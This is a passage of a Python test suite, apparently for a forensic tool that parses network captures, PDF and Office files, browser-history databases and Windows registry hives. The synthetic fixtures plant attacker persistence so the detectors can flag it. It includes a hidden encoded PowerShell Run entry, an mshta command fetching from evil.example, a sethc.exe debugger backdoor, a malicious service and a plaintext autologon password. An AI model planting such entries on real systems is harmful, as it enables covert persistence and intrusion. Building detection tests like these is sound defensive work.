        ex = struct.pack(">HH", 0x002B, 2) + b"\x03\x04" + struct.pack(">HH", 0x0033, 4) + b"\x00\x1d\x00\x00"
        sh += struct.pack(">H", len(ex)) + ex
        hs = b"\x02" + len(sh).to_bytes(3, "big") + sh
        recs += [(T + 1, e4(C, "93.184.215.14", 6, self.tcp(50010, 443, 1000, 0, 0x02))),
                 (T + 1.05, e4("93.184.215.14", C, 6, self.tcp(443, 50010, 5000, 1001, 0x12))),
                 (T + 1.06, e4(C, "93.184.215.14", 6, self.tcp(50010, 443, 1001, 5001, 0x18, ch))),
                 (T + 1.1, e4("93.184.215.14", C, 6, self.tcp(443, 50010, 5001, 1001 + len(ch), 0x18,
                                                                b"\x16\x03\x03" + struct.pack(">H", len(hs)) + hs + b"\x14\x03\x03\x00\x01\x01")))]
        d = dork.analyze_pcap(self.pcap(recs))
        self.assertEqual((d["findings"], d["flags"], d["warnings"]), ([], [], []))
        tls = next(x for x in d["sections"] if x["id"] == "tls")["rows"][0]
        self.assertEqual(tls[3:7], ["www.example.org", "TLS 1.3", "TLS_AES_128_GCM_SHA256", "h2,http/1.1"])
        self.assertEqual(tls[10], "")

    def test_link_types_and_decoding(self):
        import struct, socket
        frame = self.eth(self.ip4("10.0.0.1", "10.0.0.2", 6, self.tcp(1234, 80, 1, 1, 0x10))) + b"\x00" * 6    # Ethernet padding
        self.assertEqual(dork._pcap_decode(1, frame)[6], b"")
        q = self.ip4("10.0.0.1", "10.0.0.53", 17, self.udp(5000, 53, self.dnsmsg("sll2.example")))
        sll2 = struct.pack(">HHIHBB", 0x0800, 0, 3, 1, 0, 6) + self.MAC_A + b"\x00\x00" + q
        null = struct.pack("<I", 2) + q
        for lt, frm in ((276, sll2), (0, null), (101, q), (228, q)):
            d = dork.analyze_pcap(self.pcap([(self.T, frm)], linktype=lt))
            self.assertEqual(d["dns_queries"], [{"value": "sll2.example", "count": 1}], lt)
        self.assertEqual(dork._pcap_decode(276, sll2)[11], "02:00:00:00:00:01")
        # pcapng with nanosecond time stamps (if_tsresol = 9)
        def blk(btype, body):
            total = (12 + len(body) + 3) & ~3
            return struct.pack("<II", btype, total) + body + b"\x00" * (total - 12 - len(body)) + struct.pack("<I", total)
        shb = blk(0x0A0D0D0A, struct.pack("<IHHq", 0x1A2B3C4D, 1, 0, -1))
        idb = blk(1, struct.pack("<HHI", 1, 0, 65535) + struct.pack("<HHB", 9, 1, 9) + b"\x00" * 3 + struct.pack("<HH", 0, 0))
        frm = self.eth(q)
        ns = 1767225600123456789
        epb = blk(6, struct.pack("<IIIII", 0, ns >> 32, ns & 0xFFFFFFFF, len(frm), len(frm)) + frm)
        d = dork.analyze_pcap(shb + idb + epb)
        self.assertEqual((d["format"], d["packets"], d["start"]), ("pcapng", 1, "2026-01-01 00:00:00.123Z"))
        # a protocol it cannot read is counted, not guessed at
        d = dork.analyze_pcap(self.pcap([(self.T, b"\x00" * 40)], linktype=127))
        self.assertTrue(any("link type 127 ×1" in w for w in d["warnings"]))

    def test_route_and_page(self):
        st, ct, body, _ = dork.web_route_post("/api/pcap", self.make_capture())
        self.assertEqual(st, 200)
        data = json.loads(body)
        self.assertEqual(len(data["findings"]), 13)
        self.assertIn("JA4", dork.WEB_PAGE)
        self.assertIn('d.sections || []', dork.WEB_PAGE)


class TestDocument(unittest.TestCase):
    @staticmethod
    def make_pdf(js=True):
        body = b"%PDF-1.7\n"
        body += (b"1 0 obj\n<< /Type /Catalog /OpenAction << /S /JavaScript /JS (app.alert\\(1\\)) >> >>\nendobj\n"
                 if js else b"1 0 obj\n<< /Type /Catalog >>\nendobj\n")
        body += b"2 0 obj\n<< /URI (http://evil.example.com/x) >>\nendobj\n"
        body += b"3 0 obj\nstream\n...\nendstream\nendobj\n%%EOF\n"
        return body

    @staticmethod
    def make_ooxml(macro=True, ext=False):
        import io, zipfile
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as z:
            z.writestr("[Content_Types].xml", "<Types/>")
            z.writestr("word/document.xml", "<w:document/>")
            if macro:
                z.writestr("word/vbaProject.bin", b"\xd0\xcf\x11\xe0 fake vba")
            if ext:
                z.writestr("word/_rels/settings.xml.rels",
                           '<Relationships><Relationship Target="http://evil.example.com/t.dotm" TargetMode="External"/></Relationships>')
        return buf.getvalue()

    @staticmethod
    def make_ole():
        import struct
        ssz = 512
        ENDO, FATSECT, FREE = 0xFFFFFFFE, 0xFFFFFFFD, 0xFFFFFFFF
        header = bytearray(512)
        header[0:8] = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1"
        struct.pack_into("<HHH", header, 24, 0x003E, 0x0003, 0xFFFE)
        struct.pack_into("<H", header, 30, 9)
        struct.pack_into("<H", header, 32, 6)
        struct.pack_into("<I", header, 44, 1)
        struct.pack_into("<I", header, 48, 1)
        struct.pack_into("<I", header, 56, 4096)
        struct.pack_into("<I", header, 60, ENDO)
        struct.pack_into("<I", header, 68, ENDO)
        difat = [FREE] * 109
        difat[0] = 0
        struct.pack_into("<109I", header, 76, *difat)
        fat = [FREE] * (ssz // 4)
        fat[0] = FATSECT
        fat[1] = ENDO
        fat_sec = struct.pack("<%dI" % (ssz // 4), *fat)

        def dirent(name, etype, child=ENDO):
            e = bytearray(128)
            nm = name.encode("utf-16-le") + b"\x00\x00"
            e[:len(nm)] = nm
            struct.pack_into("<H", e, 64, len(nm))
            e[66] = etype
            struct.pack_into("<III", e, 68, 0xFFFFFFFF, 0xFFFFFFFF, child)
            struct.pack_into("<I", e, 116, ENDO)
            return bytes(e)

        d3 = bytearray(128)
        dir_sec = dirent("Root Entry", 5, child=1) + dirent("Macros", 1) + dirent("_VBA_PROJECT", 2) + bytes(d3)
        return bytes(header) + fat_sec + dir_sec

    def test_pdf_autorun(self):
        d = dork.analyze_document(self.make_pdf())
        self.assertEqual(d["type"], "PDF")
        self.assertEqual(d["version"], "1.7")
        self.assertTrue(d["suspicious"])
        self.assertEqual(d["findings"][0]["level"], "high")
        self.assertIn("http://evil.example.com/x", d["uris"])

    def test_pdf_clean(self):
        d = dork.analyze_document(self.make_pdf(js=False))
        self.assertFalse(d["suspicious"])

    def test_ooxml_macro(self):
        d = dork.analyze_document(self.make_ooxml())
        self.assertEqual(d["doc_kind"], "Word")
        self.assertTrue(d["has_macros"])
        self.assertTrue(d["suspicious"])

    def test_ooxml_external(self):
        d = dork.analyze_document(self.make_ooxml(macro=False, ext=True))
        self.assertIn("http://evil.example.com/t.dotm", d["external_targets"])
        self.assertTrue(d["suspicious"])

    def test_ole_cfb_macros(self):
        d = dork.analyze_document(self.make_ole())
        self.assertEqual(d["type"], "OLE (legacy Office / CFB)")
        self.assertIn("Macros", d["streams"])
        self.assertTrue(d["has_macros"])
        self.assertTrue(d["suspicious"])

    def test_not_document(self):
        self.assertIn("error", dork.analyze_document(b"just some text, not a document"))
        self.assertIn("error", dork.analyze_document(b""))

    def test_route_post(self):
        import json as _json
        st, ct, body, _ = dork.web_route_post("/api/document", self.make_pdf())
        self.assertEqual(st, 200)
        self.assertTrue(_json.loads(body)["suspicious"])

    def test_route_post_empty(self):
        import json as _json
        st, ct, body, _ = dork.web_route_post("/api/document", b"")
        self.assertEqual(st, 400)
        self.assertIn("error", _json.loads(body))


class TestSqlite(unittest.TestCase):
    @staticmethod
    def make_db(kind="chrome"):
        import sqlite3, tempfile, os
        fd, path = tempfile.mkstemp(suffix=".db")
        os.close(fd)
        con = sqlite3.connect(path)
        cur = con.cursor()
        if kind == "chrome":
            cur.execute("CREATE TABLE urls (id INTEGER PRIMARY KEY, url TEXT, title TEXT, visit_count INTEGER, last_visit_time INTEGER)")
            for i in range(5):
                cur.execute("INSERT INTO urls (url, title, visit_count, last_visit_time) VALUES (?,?,?,?)",
                            (f"https://example{i}.com/page", f"Example {i}", i * 3, 13300000000000000 + i))
            cur.execute("CREATE TABLE visits (id INTEGER PRIMARY KEY, url INTEGER)")
            cur.execute("CREATE INDEX urls_url_idx ON urls(url)")
        elif kind == "firefox":
            cur.execute("CREATE TABLE moz_places (id INTEGER PRIMARY KEY, url TEXT, title TEXT, visit_count INTEGER)")
            cur.execute("INSERT INTO moz_places (url, title, visit_count) VALUES ('https://ff.example/x','FF',2)")
        elif kind == "big":
            cur.execute("CREATE TABLE notes (id INTEGER PRIMARY KEY, body TEXT)")
            for i in range(2000):
                cur.execute("INSERT INTO notes (body) VALUES (?)", ("x" * 50 + str(i),))
        con.commit(); con.close()
        with open(path, "rb") as fh:
            data = fh.read()
        os.unlink(path)
        return data

    def test_header_and_schema(self):
        d = dork.analyze_sqlite(self.make_db("chrome"))
        self.assertEqual(d["encoding"], "UTF-8")
        self.assertIn("urls", [t["name"] for t in d["tables"]])
        self.assertIn("visits", [t["name"] for t in d["tables"]])
        self.assertIn("urls_url_idx", d["indexes"])

    def test_artifact_detection(self):
        self.assertIn("Chromium/Chrome history", dork.analyze_sqlite(self.make_db("chrome"))["artifacts"])
        self.assertIn("Firefox history", dork.analyze_sqlite(self.make_db("firefox"))["artifacts"])

    def test_preview_rows_and_rowid(self):
        d = dork.analyze_sqlite(self.make_db("chrome"))
        p = d["preview"]
        self.assertEqual(p["table"], "urls")
        self.assertEqual(p["columns"][1], "url")
        self.assertEqual(p["rows"][0][0], 1)   # INTEGER PRIMARY KEY shows the rowid, not NULL
        self.assertEqual(p["rows"][0][1], "https://example0.com/page")

    def test_interior_pages(self):
        # 2000 rows forces a multi-level b-tree with interior pages
        d = dork.analyze_sqlite(self.make_db("big"))
        self.assertGreater(d["page_count"], 1)
        self.assertEqual(d["preview"]["row_count_shown"], 50)
        self.assertTrue(d["preview"]["rows"][-1][1].endswith("49"))

    def test_not_sqlite(self):
        self.assertIn("error", dork.analyze_sqlite(b"not a database at all here"))
        self.assertIn("error", dork.analyze_sqlite(b""))

    def test_route_post(self):
        import json as _json
        st, ct, body, _ = dork.web_route_post("/api/sqlite", self.make_db("chrome"))
        self.assertEqual(st, 200)
        self.assertIn("Chromium/Chrome history", _json.loads(body)["artifacts"])

    def test_route_post_empty(self):
        import json as _json
        st, ct, body, _ = dork.web_route_post("/api/sqlite", b"")
        self.assertEqual(st, 400)
        self.assertIn("error", _json.loads(body))


class TestRegf(unittest.TestCase):
    @staticmethod
    def make_hive():
        import struct, datetime

        class CW:
            def __init__(self): self.buf = bytearray()
            def add(self, payload):
                total = (4 + len(payload) + 7) & ~7
                off = len(self.buf) + 32
                cell = bytearray(total)
                struct.pack_into("<i", cell, 0, -total)
                cell[4:4 + len(payload)] = payload
                self.buf += cell
                return off

        cw = CW()

        def sz(s): return s.encode("utf-16-le") + b"\x00\x00"
        d_evil = cw.add(sz("C:\\temp\\evil.exe"))
        d_legit = cw.add(sz("C:\\Program Files\\App\\app.exe"))

        def vk(name, dtype, doff, dsize):
            p = bytearray(20 + len(name))
            p[0:2] = b"vk"
            struct.pack_into("<H", p, 2, len(name))
            struct.pack_into("<I", p, 4, dsize)
            struct.pack_into("<I", p, 8, doff)
            struct.pack_into("<I", p, 12, dtype)
            struct.pack_into("<H", p, 16, 1)
            p[20:20 + len(name)] = name.encode("latin-1")
            return cw.add(bytes(p))
        vk1 = vk("Updater", 1, d_evil, len(sz("C:\\temp\\evil.exe")))
        vk2 = vk("Legit", 1, d_legit, len(sz("C:\\Program Files\\App\\app.exe")))
        vlist = cw.add(struct.pack("<II", vk1, vk2))

        def nk(name, sk_off, sk_count, v_off, v_count):
            p = bytearray(76 + len(name))
            p[0:2] = b"nk"
            struct.pack_into("<H", p, 2, 0x20)
            struct.pack_into("<Q", p, 4, int((datetime.datetime(2026, 2, 3, tzinfo=datetime.timezone.utc).timestamp() + 11644473600) * 1e7))
            struct.pack_into("<I", p, 16, 0xFFFFFFFF)
            struct.pack_into("<I", p, 20, sk_count)
            struct.pack_into("<I", p, 28, sk_off)
            struct.pack_into("<I", p, 32, 0xFFFFFFFF)
            struct.pack_into("<I", p, 36, v_count)
            struct.pack_into("<I", p, 40, v_off)
            struct.pack_into("<I", p, 44, 0xFFFFFFFF)
            struct.pack_into("<I", p, 48, 0xFFFFFFFF)
            struct.pack_into("<H", p, 68, len(name))
            p[76:76 + len(name)] = name.encode("latin-1")
            return cw.add(bytes(p))
        run_nk = nk("Run", 0xFFFFFFFF, 0, vlist, 2)
        lf = bytearray(12)
        lf[0:2] = b"lf"
        struct.pack_into("<H", lf, 2, 1)
        struct.pack_into("<II", lf, 4, run_nk, 0)
        lf_off = cw.add(bytes(lf))
        root_nk = nk("ROOT", lf_off, 1, 0xFFFFFFFF, 0)

        hbin = bytearray(32)
        hbin[0:4] = b"hbin"
        struct.pack_into("<I", hbin, 8, ((32 + len(cw.buf) + 4095) & ~4095))
        bin_size = (32 + len(cw.buf) + 4095) & ~4095
        bins = hbin + bytes(cw.buf) + b"\x00" * (bin_size - 32 - len(cw.buf))
        base = bytearray(4096)
        base[0:4] = b"regf"
        struct.pack_into("<II", base, 4, 1, 1)
        struct.pack_into("<I", base, 20, 1)
        struct.pack_into("<I", base, 24, 3)
        struct.pack_into("<I", base, 36, root_nk)
        struct.pack_into("<I", base, 40, len(bins))
        nm = "CRAFTED".encode("utf-16-le")
        base[48:48 + len(nm)] = nm
        return bytes(base) + bytes(bins)

    def test_version_and_name(self):
        d = dork.analyze_regf(self.make_hive())
        self.assertEqual(d["version"], "1.3")
        self.assertEqual(d["hive_name"], "CRAFTED")

    def test_keys_and_values(self):
        d = dork.analyze_regf(self.make_hive())
        self.assertEqual(d["key_count"], 2)
        paths = {k["path"]: k for k in d["keys"]}
        self.assertIn("ROOT\\Run", paths)
        vals = {v["name"]: v["value"] for v in paths["ROOT\\Run"]["values"]}
        self.assertEqual(vals["Updater"], "C:\\temp\\evil.exe")
        self.assertEqual(vals["Legit"], "C:\\Program Files\\App\\app.exe")

    def test_notable_run_key(self):
        d = dork.analyze_regf(self.make_hive())
        self.assertTrue(any(n["level"] == "high" and "Run" in n["path"] for n in d["notable"]))

    def test_not_hive(self):
        self.assertIn("error", dork.analyze_regf(b"not a registry hive at all"))
        self.assertIn("error", dork.analyze_regf(b""))

    def test_route_post(self):
        import json as _json
        st, ct, body, _ = dork.web_route_post("/api/regf", self.make_hive())
        self.assertEqual(st, 200)
        self.assertEqual(_json.loads(body)["hive_name"], "CRAFTED")

    def test_route_post_empty(self):
        import json as _json
        st, ct, body, _ = dork.web_route_post("/api/regf", b"")
        self.assertEqual(st, 400)
        self.assertIn("error", _json.loads(body))

    @staticmethod
    def build_hive(tree, hive_name="TEST"):
        """A regf hive from (name, [(value name, type, bytes)], [subtrees], last-write datetime); values over 16344 bytes
        are stored the way Windows stores them, as 'db' big-data records."""
        import struct, datetime
        cells = bytearray()

        def add(payload):
            total = (4 + len(payload) + 7) & ~7
            off = len(cells) + 32
            cell = bytearray(total)
            struct.pack_into("<i", cell, 0, -total)
            cell[4:4 + len(payload)] = payload
            cells.extend(cell)
            return off

        def value(name, vtype, data):
            nb = name.encode("latin-1")
            if len(data) <= 4:
                size, doff = len(data) | 0x80000000, int.from_bytes(data.ljust(4, b"\0"), "little")
            elif len(data) > 16344:
                segs = [add(data[i:i + 16344]) for i in range(0, len(data), 16344)]
                lst = add(struct.pack("<%dI" % len(segs), *segs))
                size, doff = len(data), add(b"db" + struct.pack("<HI", len(segs), lst))
            else:
                size, doff = len(data), add(data)
            p = bytearray(20 + len(nb))
            p[0:2] = b"vk"
            struct.pack_into("<HIIIH", p, 2, len(nb), size, doff, vtype, 1 if nb else 0)
            p[20:] = nb
            return add(bytes(p))

        def key(node):
            name, vals, kids, when = (list(node) + [None] * 4)[:4]
            koffs = [key(k) for k in kids or []]
            sk = add(b"lf" + struct.pack("<H", len(koffs)) + b"".join(struct.pack("<II", o, 0) for o in koffs)) if koffs else 0xFFFFFFFF
            voffs = [value(*v) for v in vals or []]
            vl = add(struct.pack("<%dI" % len(voffs), *voffs)) if voffs else 0xFFFFFFFF
            nb = name.encode("latin-1")
            p = bytearray(76 + len(nb))
            p[0:2] = b"nk"
            struct.pack_into("<H", p, 2, 0x20)
            w = when or datetime.datetime(2026, 2, 3, tzinfo=datetime.timezone.utc)
            struct.pack_into("<Q", p, 4, int((w.timestamp() + 11644473600) * 1e7))
            struct.pack_into("<IIII", p, 20, len(koffs), 0, sk, 0xFFFFFFFF)
            struct.pack_into("<II", p, 36, len(voffs), vl)
            struct.pack_into("<H", p, 68, len(nb))
            p[76:] = nb
            return add(bytes(p))

        root = key(tree)
        size = (32 + len(cells) + 4095) & ~4095
        hbin = bytearray(32)
        hbin[0:4] = b"hbin"
        struct.pack_into("<II", hbin, 4, 0, size)
        body = (bytes(hbin) + bytes(cells)).ljust(size, b"\0")
        base = bytearray(4096)
        base[0:4] = b"regf"
        struct.pack_into("<II", base, 20, 1, 5)
        struct.pack_into("<II", base, 36, root, len(body))
        base[48:48 + 2 * len(hive_name)] = hive_name.encode("utf-16-le")
        return bytes(base) + body

    def test_decoded_artifacts(self):
        import struct, datetime, codecs
        U = datetime.timezone.utc
        sz = lambda t: t.encode("utf-16-le") + b"\0\0"
        dw = lambda n: struct.pack("<I", n & 0xFFFFFFFF)
        ft = lambda *a: struct.pack("<Q", int((datetime.datetime(*a, tzinfo=U).timestamp() + 11644473600) * 1e7))
        st = lambda y, mo, d, h, mi: struct.pack("<8H", y, mo, 0, d, h, mi, 0, 0)
        S, B, D = 1, 3, 4
        when = datetime.datetime(2026, 3, 5, 6, 7, 8, tzinfo=U)
        # ShimCache, Windows 10 layout, big enough (> 16344 bytes) to be stored as big data
        ents = [("C:\\Users\\alice\\Downloads\\evil.exe", ft(2026, 1, 2, 3, 4, 5))] + \
               [(f"C:\\Program Files\\Vendor\\tool{i:03d}\\app.exe", ft(2025, 5, 6, 7, 8, 9)) for i in range(299)]
        shim = bytearray(dw(0x34) + b"\0" * 0x30)
        for path, t in ents:
            pb = path.encode("utf-16-le")
            body = struct.pack("<H", len(pb)) + pb + t + dw(4) + b"DATA"
            shim += b"10ts" + dw(0) + dw(len(body)) + body
        self.assertGreater(len(shim), 16344)
        ua = lambda runs, ms, *t: dw(0) + dw(runs) + dw(runs) + dw(ms) + b"\0" * 44 + ft(*t) + dw(0)
        F = lambda last, pwset, acb, failed, logons: (b"\0" * 8 + (ft(*last) if last else b"\0" * 8) + b"\0" * 8 + ft(*pwset) + b"\0" * 8
                                                     + b"\0" * 8 + dw(0) + dw(0) + struct.pack("<HHHH", acb, 0, 0, 0) + struct.pack("<HH", failed, logons) + b"\0" * 12)
        props = lambda first, last: ("Properties", [], [("{83da6326-97a6-4088-9453-a1923f573b29}", [], [
            ("0064", [("", 0xFFFF0010, ft(*first))]), ("0066", [("", 0xFFFF0010, ft(*last))])])])
        tree = ("ROOT", [], [
            ("Select", [("Current", D, dw(1))]),
            ("ControlSet001", [], [
                ("Control", [], [
                    ("ComputerName", [], [("ComputerName", [("ComputerName", S, sz("DESKTOP-TEST"))])]),
                    ("TimeZoneInformation", [("TimeZoneKeyName", S, sz("Central Europe Standard Time")), ("ActiveTimeBias", D, dw(-60))]),
                    ("Windows", [("ShutdownTime", B, ft(2026, 3, 1, 22, 15, 0))]),
                    ("Session Manager", [], [("AppCompatCache", [("AppCompatCache", B, bytes(shim))])])]),
                ("Enum", [], [("USBSTOR", [], [
                    ("Disk&Ven_SanDisk&Prod_Cruzer_Blade&Rev_1.00", [], [
                        ("4C530001230712103412&0", [("FriendlyName", S, sz("SanDisk Cruzer Blade USB Device"))], [props((2026, 1, 2, 9, 0, 0), (2026, 2, 3, 10, 0, 0))])]),
                    ("Disk&Ven_Generic&Prod_Flash_Disk&Rev_8.07", [], [("7&2a7b3c1&0", [], [], when)])])]),
                ("Services", [], [
                    ("EvilSvc", [("Start", D, dw(2)), ("ImagePath", 2, sz("C:\\ProgramData\\svc\\evil.exe"))]),
                    ("WinDefend", [("Start", D, dw(2)), ("ImagePath", 2, sz("\"C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.1\\MsMpEng.exe\""))]),
                    ("Dnscache", [("Start", D, dw(2)), ("ImagePath", 2, sz("%SystemRoot%\\system32\\svchost.exe -k NetworkService"))]),
                    ("Tcpip", [], [("Parameters", [], [("Interfaces", [], [
                        ("{11111111-2222-3333-4444-555555555555}", [("DhcpIPAddress", S, sz("192.168.1.23")), ("DhcpServer", S, sz("192.168.1.1")),
                                                                    ("DhcpDomain", S, sz("home.lan")), ("LeaseObtainedTime", D, dw(1767225600))]),
                        ("{66666666-2222-3333-4444-555555555555}", [("DhcpIPAddress", S, sz("0.0.0.0"))])])])])])]),
            ("Microsoft", [], [
                ("Windows NT", [], [("CurrentVersion", [
                    ("ProductName", S, sz("Windows 10 Pro")), ("CurrentBuild", S, sz("22631")), ("DisplayVersion", S, sz("23H2")),
                    ("UBR", D, dw(3007)), ("EditionID", S, sz("Professional")), ("InstallDate", D, dw(1735689600)),
                    ("RegisteredOwner", S, sz("Alice"))], [
                    ("Winlogon", [("Shell", S, sz("explorer.exe")), ("Userinit", S, sz("C:\\Windows\\system32\\userinit.exe,")),
                                  ("AutoAdminLogon", S, sz("1")), ("DefaultUserName", S, sz("alice")), ("DefaultPassword", S, sz("Summer2026!"))]),
                    ("Image File Execution Options", [], [("sethc.exe", [("Debugger", S, sz("C:\\Windows\\System32\\cmd.exe"))]),
                                                          ("notepad.exe", [("GlobalFlag", D, dw(0))])]),
                    ("NetworkList", [], [("Profiles", [], [
                        ("{AAAAAAAA-0000-0000-0000-000000000001}", [("ProfileName", S, sz("CoffeeShop WiFi")), ("NameType", D, dw(71)),
                                                                    ("DateCreated", B, st(2025, 11, 2, 8, 30)), ("DateLastConnected", B, st(2026, 2, 20, 17, 45))]),
                        ("{AAAAAAAA-0000-0000-0000-000000000002}", [("ProfileName", S, sz("Corp VPN")), ("NameType", D, dw(23)),
                                                                    ("DateCreated", B, st(2025, 1, 5, 9, 0)), ("DateLastConnected", B, st(2025, 12, 1, 9, 0))])])]),
                    ("ProfileList", [], [("S-1-5-18", [("ProfileImagePath", 2, sz("%systemroot%\\system32\\config\\systemprofile"))]),
                                         ("S-1-5-21-1-2-3-1001", [("ProfileImagePath", 2, sz("C:\\Users\\alice"))])])])]),
                ("Windows", [], [("CurrentVersion", [], [
                    ("Run", [("OneDrive", S, sz("\"C:\\Users\\alice\\AppData\\Local\\Microsoft\\OneDrive\\OneDrive.exe\" /background")),
                             ("Updater", S, sz("powershell.exe -w hidden -enc SQBFAFgA")),
                             ("Helper", S, sz("C:\\Users\\alice\\AppData\\Roaming\\helper\\helper.exe"))]),
                    ("Uninstall", [], [("7-Zip", [("DisplayName", S, sz("7-Zip 23.01 (x64)")), ("DisplayVersion", S, sz("23.01")),
                                                  ("Publisher", S, sz("Igor Pavlov")), ("InstallDate", S, sz("20250110"))]),
                                       ("{no-name}", [("SystemComponent", D, dw(1))])])])])]),
            ("SAM", [], [("Domains", [], [("Account", [], [("Users", [], [
                ("000001F4", [("F", B, F(None, (2025, 1, 1, 0, 0, 0), 0x0211, 0, 0))]),
                ("000001F5", [("F", B, F(None, (2025, 1, 1, 0, 0, 0), 0x0214, 0, 0))]),
                ("000003E9", [("F", B, F((2026, 3, 4, 8, 9, 10), (2026, 1, 15, 12, 0, 0), 0x0210, 3, 42))]),
                ("Names", [], [("Administrator", [("", 0x1F4, b"")]), ("Guest", [("", 0x1F5, b"")]), ("alice", [("", 0x3E9, b"")])])])])])]),
            ("Software", [], [
                ("Microsoft", [], [
                    ("Windows", [], [("CurrentVersion", [], [
                        ("Run", [("Evil", S, sz("mshta.exe http://evil.example/x.hta"))]),
                        ("Explorer", [], [
                            ("UserAssist", [], [("{CEBFF5CD-ACE2-4F4F-9178-9926F41749EA}", [], [("Count", [
                                (codecs.encode("{6D809377-6AF0-444B-8957-A3773F02200E}\\Mozilla Firefox\\firefox.exe", "rot_13"), B, ua(14, 125000, 2026, 3, 1, 12, 0, 0)),
                                (codecs.encode("C:\\Users\\alice\\Downloads\\evil.exe", "rot_13"), B, ua(1, 0, 2026, 3, 2, 13, 0, 0)),
                                (codecs.encode("UEME_CTLSESSION", "rot_13"), B, b"\0" * 1612)])])]),
                            ("RecentDocs", [("0", B, sz("report.docx") + b"\x14\x00shellitem"), ("1", B, sz("secret.pdf") + b"\x10\x00junk"),
                                            ("MRUListEx", B, dw(1) + dw(0) + dw(0xFFFFFFFF))], [], when),
                            ("RunMRU", [("a", S, sz("cmd\\1")), ("b", S, sz("\\\\fileserver\\share\\1")), ("MRUList", S, sz("ba"))]),
                            ("WordWheelQuery", [("0", B, sz("passwords")), ("MRUListEx", B, dw(0) + dw(0xFFFFFFFF))]),
                            ("TypedPaths", [("url1", S, sz("C:\\Users\\alice\\Desktop\\loot")), ("url2", S, sz("\\\\fileserver\\share"))]),
                            ("MountPoints2", [], [("##fileserver#share", [], [], when), ("{abcdef01-0000-0000-0000-000000000000}", [], [],
                                                                                         datetime.datetime(2026, 1, 1, tzinfo=U))])])])]),
                    ("Internet Explorer", [], [("TypedURLs", [("url1", S, sz("http://intranet.local/"))]),
                                               ("TypedURLsTime", [("url1", B, ft(2026, 2, 2, 2, 2, 2))])])])]),
            ("Root", [], [("InventoryApplicationFile", [], [("evil.exe|0123456789abcdef", [
                ("LowerCaseLongPath", S, sz("c:\\users\\alice\\downloads\\evil.exe")), ("FileId", S, sz("0000" + "ab" * 20)),
                ("Publisher", S, sz("")), ("LinkDate", S, sz("01/02/2026 03:04:05"))])])])])
        d = dork.analyze_regf(self.build_hive(tree, "SYNTH"))
        self.assertNotIn("error", d)
        self.assertEqual(d["warnings"], [])
        a = {x["id"]: x for x in d["artifacts"]}
        kv = lambda sid: dict(a[sid]["rows"])
        sysd = kv("system")
        self.assertEqual(sysd["Computer name"], "DESKTOP-TEST")
        self.assertIn("UTC+01:00", sysd["Time zone"])
        self.assertEqual(sysd["Last shutdown"], "2026-03-01 22:15:00 UTC")
        usb = a["usb"]["rows"]
        self.assertEqual(usb[0], ["SanDisk Cruzer Blade USB Device", "4C530001230712103412", "2026-01-02 09:00:00 UTC", "2026-02-03 10:00:00 UTC", ""])
        self.assertEqual((usb[1][0], usb[1][1][:11], usb[1][3]), ("Generic Flash Disk", "7&2a7b3c1&0", "2026-03-05 06:07:08 UTC"))
        self.assertEqual(a["ifaces"]["rows"], [["192.168.1.23", "192.168.1.1", "home.lan", "2026-01-01 00:00:00 UTC", "{11111111-2222-3333-4444-555555555555}"]])
        shim = a["shimcache"]
        self.assertEqual((shim["total"], shim["rows"][0]), (300, ["C:\\Users\\alice\\Downloads\\evil.exe", "2026-01-02 03:04:05 UTC"]))
        osd = kv("os")
        self.assertTrue(osd["Windows"].startswith("Windows 11 Pro"))                        # build 22631 says "Windows 10" in the hive
        self.assertEqual((osd["Version"], osd["Installed"]), ("23H2 build 22631.3007", "2025-01-01 00:00:00 UTC"))
        nets = a["networks"]["rows"]
        self.assertEqual(nets[0], ["CoffeeShop WiFi", "wireless", "2025-11-02 08:30:00", "2026-02-20 17:45:00"])  # last connected first
        self.assertEqual(nets[1][:2], ["Corp VPN", "VPN"])
        self.assertIn(["C:\\Users\\alice", "S-1-5-21-1-2-3-1001", "2026-02-03 00:00:00 UTC"], a["profiles"]["rows"])
        auto = {(r[0], r[1]): r for r in a["autostart"]["rows"]}
        self.assertEqual(auto[("Run (all users)", "OneDrive")][3], "")                       # a known per-user app: not flagged
        self.assertEqual(auto[("Run (all users)", "Updater")][3], "script host or download cradle")
        self.assertEqual(auto[("Run (all users)", "Helper")][3], "runs from a user-writable folder")
        self.assertEqual(auto[("Run (this user)", "Evil")][3], "script host or download cradle")
        self.assertIn(("IFEO sethc.exe", "Debugger"), auto)
        self.assertIn(("Service EvilSvc", "automatic"), auto)
        self.assertFalse(any("WinDefend" in k[0] or "Dnscache" in k[0] for k in auto))      # Defender's ProgramData folder is known
        self.assertIn("3 automatic services in total", a["autostart"]["note"])
        self.assertEqual(a["programs"]["rows"], [["7-Zip 23.01 (x64)", "23.01", "Igor Pavlov", "2025-01-10", "2026-02-03 00:00:00 UTC"]])
        sam = {r[0]: r for r in a["sam"]["rows"]}
        self.assertEqual(sam["alice"], ["alice", "1001", "2026-03-04 08:09:10 UTC", "2026-01-15 12:00:00 UTC", "42", "3", "", "enabled"])
        self.assertEqual((sam["Administrator"][7], sam["Guest"][7], sam["Administrator"][2]), ("disabled", "enabled", "never"))
        ua = a["userassist"]["rows"]
        self.assertEqual(ua[0], ["C:\\Users\\alice\\Downloads\\evil.exe", "program", 1, "", "2026-03-02 13:00:00 UTC"])   # newest first
        self.assertEqual(ua[1], ["%ProgramFiles%\\Mozilla Firefox\\firefox.exe", "program", 14, "2m 5s", "2026-03-01 12:00:00 UTC"])
        self.assertEqual(len(ua), 2)                                                          # UEME_ entries are bookkeeping
        self.assertEqual(a["recentdocs"]["rows"], [[1, "secret.pdf"], [2, "report.docx"]])
        self.assertIn("2026-03-05 06:07:08 UTC", a["recentdocs"]["note"])
        self.assertEqual(a["runmru"]["rows"], [[1, "\\\\fileserver\\share"], [2, "cmd"]])
        self.assertEqual(a["wordwheel"]["rows"], [[1, "passwords"]])
        self.assertEqual(a["typed"]["rows"], [["Explorer address bar", "C:\\Users\\alice\\Desktop\\loot", ""], ["Explorer address bar", "\\\\fileserver\\share", ""],
                                              ["Internet Explorer / Edge (legacy)", "http://intranet.local/", "2026-02-02 02:02:02 UTC"]])
        self.assertEqual(a["mounts"]["rows"][0], ["\\\\fileserver\\share", "network share", "2026-03-05 06:07:08 UTC"])
        self.assertEqual(a["amcache"]["rows"], [["c:\\users\\alice\\downloads\\evil.exe", "ab" * 20, "", "01/02/2026 03:04:05", "2026-02-03 00:00:00 UTC"]])
        titles = [(f["level"], f["title"]) for f in d["findings"]]
